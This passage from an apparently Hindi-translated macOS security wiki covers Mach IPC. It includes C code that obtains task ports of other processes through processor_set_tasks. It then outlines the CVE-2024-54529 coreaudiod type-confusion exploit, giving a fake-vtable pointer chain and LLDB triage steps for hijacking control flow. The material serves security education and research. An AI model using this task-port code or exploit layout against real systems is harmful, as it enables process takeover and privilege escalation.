#include <mach/mach_init.h>
#include <mach/mach_port.h>
#include <mach/vm_map.h>
#include <mach/task.h>
#include <mach/task_info.h>
#include <mach/mach_traps.h>
#include <mach/mach_error.h>
#include <mach/thread_act.h>
#include <mach/thread_info.h>
#include <mach-o/loader.h>
#include <mach-o/nlist.h>
#include <sys/ptrace.h>

mach_port_t task_for_pid_workaround(int Pid)
{

  host_t        myhost = mach_host_self(); // host self is host priv if you're root anyway..
  mach_port_t   psDefault;
  mach_port_t   psDefault_control;

  task_array_t  tasks;
  mach_msg_type_number_t numTasks;
  int i;

   thread_array_t       threads;
   thread_info_data_t   tInfo;

  kern_return_t kr;

  kr = processor_set_default(myhost, &psDefault);

  kr = host_processor_set_priv(myhost, psDefault, &psDefault_control);
 if (kr != KERN_SUCCESS) { fprintf(stderr, "host_processor_set_priv failed with error %x\n", kr);
         mach_error("host_processor_set_priv",kr); exit(1);}

  printf("So far so good\n");

  kr = processor_set_tasks(psDefault_control, &tasks, &numTasks);
  if (kr != KERN_SUCCESS) { fprintf(stderr,"processor_set_tasks failed with error %x\n",kr); exit(1); }

  for (i = 0; i < numTasks; i++)
        {
                int pid;
                pid_for_task(tasks[i], &pid);
                printf("TASK %d PID :%d\n", i,pid);
				char pathbuf[PROC_PIDPATHINFO_MAXSIZE];
				if (proc_pidpath(pid, pathbuf, sizeof(pathbuf)) > 0) {
					printf("Command line: %s\n", pathbuf);
				} else {
					printf("proc_pidpath failed: %s\n", strerror(errno));
				}
            if (pid == Pid){
                printf("Found\n");
                return (tasks[i]);
            }
        }

   return (MACH_PORT_NULL);
} // end workaround



int main(int argc, char *argv[]) {
    /*if (argc != 2) {
        fprintf(stderr, "Usage: %s <PID>\n", argv[0]);
        return 1;
    }

    pid_t pid = atoi(argv[1]);
    if (pid <= 0) {
        fprintf(stderr, "Invalid PID. Please enter a numeric value greater than 0.\n");
        return 1;
    }*/

    int pid = 1;

    task_for_pid_workaround(pid);
    return 0;
}

```
````

</details>

## XPC

### <span class="translation-source-anchor" id="basic-information-1"></span>बुनियादी जानकारी

XPC का पूरा नाम XNU (macOS द्वारा उपयोग किया जाने वाला kernel) inter-Process Communication है। यह macOS और iOS पर **प्रोसेसों के बीच संचार** का एक framework है। XPC सिस्टम पर **अलग-अलग प्रोसेसों के बीच सुरक्षित, asynchronous method calls** करने का एक तरीका प्रदान करता है। यह Apple के सुरक्षा दृष्टिकोण का हिस्सा है और **अलग-अलग विशेषाधिकारों वाले applications बनाने** की सुविधा देता है, जिनमें प्रत्येक **component** अपना काम करने के लिए **केवल आवश्यक permissions** के साथ चलता है। इससे किसी compromised process से होने वाला संभावित नुकसान सीमित रहता है।

यह **संचार कैसे काम करता है** और यह **किस तरह असुरक्षित हो सकता है**, इसकी अधिक जानकारी के लिए देखें:


{{#ref}}
macos-xpc/
{{#endref}}

## MIG - Mach Interface Generator

MIG को Mach IPC का code बनाने की प्रक्रिया **सरल बनाने** के लिए बनाया गया था। इसकी वजह यह है कि RPC को प्रोग्राम करने में बहुत-सा काम एक जैसे चरणों से जुड़ा होता है (arguments को pack करना, msg भेजना, server में data को unpack करना...)।

MIC मूलतः एक दी गई परिभाषा (IDL -Interface Definition language-) के अनुसार server और client के बीच संचार के लिए **आवश्यक code तैयार करता है**। भले ही तैयार किया गया code अव्यवस्थित हो, developer को केवल उसे import करना होगा और उसका code पहले की तुलना में बहुत सरल हो जाएगा।

अधिक जानकारी के लिए देखें:


{{#ref}}
macos-mig-mach-interface-generator.md
{{#endref}}

## <span class="translation-source-anchor" id="mig-handler-type-confusion---fake-vtable-pointer-chain-hijack"></span>MIG handler में type confusion -> नकली vtable pointer-chain hijack

यदि कोई MIG handler **Mach message में दिए गए ID से एक C++ object प्राप्त करता है** (उदाहरण के लिए, किसी आंतरिक Object Map से) और फिर **उसके वास्तविक dynamic type को सत्यापित किए बिना उसे एक विशिष्ट concrete type मान लेता है**, तो बाद के virtual calls हमलावर-नियंत्रित pointers के माध्यम से dispatch हो सकते हैं। `coreaudiod` की `com.apple.audio.audiohald` service (CVE-2024-54529) में, `_XIOContext_Fetch_Workgroup_Port` ने खोजे गए `HALS_Object` को `ioct` के रूप में उपयोग किया और इस तरह vtable call निष्पादित की:<sup>[[9]](#references)</sup>

```asm
mov rax, qword ptr [rdi]
call qword ptr [rax + 0x168]  ; indirect call through vtable slot
```

क्योंकि `rax` **कई dereferences** से प्राप्त होता है, इसलिए exploitation के लिए एक overwrite के बजाय एक व्यवस्थित pointer chain की आवश्यकता होती है। एक काम करने वाला layout:

1. **गलत प्रकार के रूप में समझे गए heap object** (जिसे `ioct` माना जाता है) में, attacker-controlled memory की ओर इंगित करने वाला **+0x68 पर एक pointer** रखें।
2. उस नियंत्रित memory में, एक **fake vtable** की ओर इंगित करने वाला **+0x0 पर एक pointer** रखें।
3. fake vtable में, **+0x168 पर call target** लिखें, ताकि `[rax+0x168]` को dereference करते समय handler हमलावर द्वारा चुने गए code पर jump करे।

वैचारिक रूप से:

```
HALS_Object + 0x68  -> controlled_object
*(controlled_object + 0x0) -> fake_vtable
*(fake_vtable + 0x168)     -> RIP target
```

### <span class="translation-source-anchor" id="lldb-triage-to-anchor-the-gadget"></span>गैजेट को स्थापित करने के लिए LLDB ट्रायेज

1. **क्रैश पैदा करने वाले हैंडलर पर ब्रेकपॉइंट लगाएँ** (या `mach_msg`/`dispatch_mig_server` पर) और डिस्पैच चेन की पुष्टि करने के लिए क्रैश ट्रिगर करें (`HALB_MIGServer_server -> dispatch_mig_server -> _XIOContext_Fetch_Workgroup_Port`)।
2. क्रैश फ़्रेम में, **अप्रत्यक्ष कॉल स्लॉट का ऑफ़सेट** प्राप्त करने के लिए डिसअसेंबल करें (`call qword ptr [rax + 0x168]`)।
3. रजिस्टरों और मेमोरी की जाँच करके सत्यापित करें कि `rdi` (बेस ऑब्जेक्ट) और `rax` (vtable पॉइंटर) कहाँ से आते हैं और क्या नियंत्रित डेटा से ऊपर दिए गए ऑफ़सेट तक पहुँचा जा सकता है।
4. हीप को इस तरह व्यवस्थित करने के लिए ऑफ़सेट मैप का उपयोग करें कि **0x68 -> 0x0 -> 0x168** चेन बने, और type confusion को Mach सेवा के भीतर एक भरोसेमंद control-flow hijack में बदलें।

## <span class="translation-source-anchor" id="संदरभ"></span>References

- [1] [Mach पोर्ट्स – Darling दस्तावेज़](https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html)
- [2] [macOS पर कोड इंजेक्शन – knight.sc](https://knight.sc/malware/2019/03/15/code-injection-on-macos.html)
- [3] [knightsc/inject.c – किसी रिमोट Mach टास्क में dlopen के ज़रिए dylib इंजेक्शन (Gist)](https://gist.github.com/knightsc/45edfc4903a9d2fa9f5905f60b02ce5a)
- [4] [एक साथ सब न बोलें: audit token spoofing के ज़रिए macOS पर विशेषाधिकार बढ़ाना – Sector 7](https://sector7.computest.nl/post/2023-10-xpc-audit-token-spoofing/)
- [5] [XNU — `osfmk/mach/message.h` (Mach संदेश संरचनाएँ और फ़्लैग)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/mach/message.h)
- [6] [XNU — `osfmk/mach/mach_port.defs` (पोर्ट में बदलाव के लिए MIG इंटरफ़ेस)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/mach/mach_port.defs)
- [7] [XNU — `osfmk/mach/task.defs` (`task_for_pid`, थ्रेड/टास्क पोर्ट ऑपरेशन)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/mach/task.defs)
- [8] [task_get_special_port – MIT Darwin XNU मैनुअल](https://web.mit.edu/darwin/src/modules/xnu/osfmk/man/task_get_special_port.html)
- [9] [Project Zero – ध्वनि अवरोध 2](https://projectzero.google/2026/01/sound-barrier-2.html)
- [10] [processor_set_tasks() की kernel memory तक पहुँच संबंधी भेद्यता के बारे में – reverse.put.as](https://reverse.put.as/2014/05/05/about-the-processor_set_tasks-access-to-kernel-memory-vulnerability/)
- [11] [XNU — `osfmk/ipc/ipc_port.h` (पोर्ट अधिकार और आंतरिक संरचना)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/ipc/ipc_port.h)

{{#include ../../../../banners/hacktricks-training.md}}
